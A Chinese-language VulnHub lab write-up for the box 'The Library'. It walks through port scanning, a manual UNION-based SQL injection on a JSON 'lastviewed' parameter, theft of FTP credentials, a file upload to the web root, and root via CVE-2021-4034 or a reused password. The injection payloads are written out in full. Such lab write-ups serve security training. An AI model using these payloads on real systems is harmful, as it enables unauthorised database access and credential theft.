---
title: "VulnHub · The Library"
published: 2024-10-11T13:32:00.000+00:00
description: "无匿名登录： 然后看了一下80端口，这里有个坑点，也是没有发现sql注入的原因： 这里的payload是：{\"lastviewed\"==\"Netherlands\"} 得改成\"{\"lastviewed\"==\"'Netherlands'\"}“才"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

无匿名登录：

![](./img-04.webp)

然后看了一下80端口，这里有个坑点，也是没有发现sql注入的原因：

这里的payload是：{"lastviewed"=="Netherlands"}

得改成"{"lastviewed"=="'Netherlands'"}“才能正常执行功能

![](./img-05.webp)

![](./img-06.webp)

后续就是手动注入：

查看版本

"{"lastviewed"=="'Netherlands'union select version();#"}"

![](./img-07.webp)

判断回显："{"lastviewed"=="'Nethe11rlands'union select 1;#"}"

![](./img-08.webp)

"{"lastviewed"=="'Nethe11rlands'union select group_concat(database()) ;#"}"

查询到当前数据库为library:

![](./img-09.webp)

"{"lastviewed"=="'Nethe11rlands'union select group_concat(table_name) from information_schema.tables where table_schema='library'#"}"

查询到当前数据库下有两个表：access,countries

![](./img-10.webp)

查看access表里面的列名：

"{"lastviewed"=="'Nethe11rlands'union select group_concat(column_name) from information_schema.columns where table_name='access' #"}"

id,service,username,password

![](./img-11.webp)

查询账号密码：

"{"lastviewed"=="'Nethe11rlands'union select group_concat('\n',id,'\n',service,'\n',username,'\n',password) from access #"}"

1

ftp

globus

AroundTheWorld

![](./img-12.webp)

成功连接FTP，ls发现具有html写入权限：

![](./img-13.webp)

这里最好别用echo，都是kaili里面，还是用vim吧：

![](./img-14.webp)

## 提权

2021-4034：

![](./img-15.webp)

还有一种提权方式：root密码是password，和数据库密码一样